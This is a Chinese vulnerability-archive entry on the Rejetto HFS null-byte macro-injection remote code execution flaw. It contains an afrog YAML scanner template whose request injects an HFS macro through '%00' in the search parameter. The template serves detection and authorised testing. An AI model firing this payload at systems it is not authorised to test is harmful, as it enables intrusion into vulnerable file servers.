---
title: 'hfs-rce: HFS 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: hfs rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hfs-rce.yaml
biupoc_url: https://poc.biu.life/ti/Tvz1VEmlRqQ1Nn6hEXg7_tEL7KG2aUs80zXkuuGeQLGGj_mZbaqP02nGrERRRUvJvZNm_cm-b0FHrUDx_PqrMQ
references:
- https://www.ddosi.org/cve-2024-23692/
- https://github.com/vanboomqi/CVE-2024-23692/blob/main/readme.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Hfs/Hfs%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/weixin_30527323/article/details/94862967
- https://cn-sec.com/archives/824896.html
- https://starmap.dbappsecurity.com.cn/info/5708
- https://avd.aliyun.com/detail?id=AVD-2024-39943
- https://github.com/jakabakos/CVE-2024-23692-RCE-in-Rejetto-HFS
- https://www.exploit-db.com/exploits/52102
- https://nvd.nist.gov/vuln/detail/CVE-2024-23692
- https://www.exploit-db.com/exploits/34668
- https://nvd.nist.gov/vuln/detail/CVE-2014-6287
---

# hfs-rce: HFS 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Tvz1VEmlRqQ1Nn6hEXg7_tEL7KG2aUs80zXkuuGeQLGGj_mZbaqP02nGrERRRUvJvZNm_cm-b0FHrUDx_PqrMQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hfs rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HTTP File Server是一款专为个人用户所设计的HTTP文件服务器，它提供虚拟档案系统，支持新增、移除虚拟档案资料夹等。Rejetto HTTP File Server 2.3c及之前版本中的parserLib.pas文件中的‘findMacroMarker’函数中存在安全漏洞，该漏洞源于parserLib.pas文件没有正确处理空字节。远程攻击者可借助搜索操作中的‘%00’序列利用该漏洞执行任意程序。 product="HFS"

## PoC

```yaml
id: hfs-rce

info:
  name: HFS 远程命令执行漏洞
  author: laohuan12138
  severity: high
  verified: true
  description: |-
    HTTP File Server是一款专为个人用户所设计的HTTP文件服务器，它提供虚拟档案系统，支持新增、移除虚拟档案资料夹等。
    Rejetto HTTP File Server 2.3c及之前版本中的parserLib.pas文件中的‘findMacroMarker’函数中存在安全漏洞，该漏洞源于parserLib.pas文件没有正确处理空字节。远程攻击者可借助搜索操作中的‘%00’序列利用该漏洞执行任意程序。 product="HFS"
  reference:
    - https://www.shuzhiduo.com/A/Ae5RqXBmJQ/
  tags: hfs,rce
  created: 2023/09/02

set:
  randomword: randomLowercase(8)
  hostname: request.url.host
rules:
  r0:
    request:
      raw: |
        GET /?search==%00{.cookie|out|value%3d{{randomword}}.}
        Host: {{hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:99.0) Gecko/20100101 Firefox/99.0
        Content-Type: application/x-www-form-urlencoded
    expression: response.status == 200 && response.raw_header.bcontains(bytes(randomword))
expression: r0()
```

独立文件：[`pocs/2025/2025_hfs-rce-hfs-远程命令执行漏洞.yaml`](../../pocs/2025/2025_hfs-rce-hfs-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hfs-rce.yaml
- https://www.ddosi.org/cve-2024-23692/
- https://github.com/vanboomqi/CVE-2024-23692/blob/main/readme.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Hfs/Hfs%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/weixin_30527323/article/details/94862967
- https://cn-sec.com/archives/824896.html
- https://starmap.dbappsecurity.com.cn/info/5708
- https://avd.aliyun.com/detail?id=AVD-2024-39943
- https://github.com/jakabakos/CVE-2024-23692-RCE-in-Rejetto-HFS
- https://www.exploit-db.com/exploits/52102
- https://nvd.nist.gov/vuln/detail/CVE-2024-23692
- https://www.exploit-db.com/exploits/34668
- https://nvd.nist.gov/vuln/detail/CVE-2014-6287
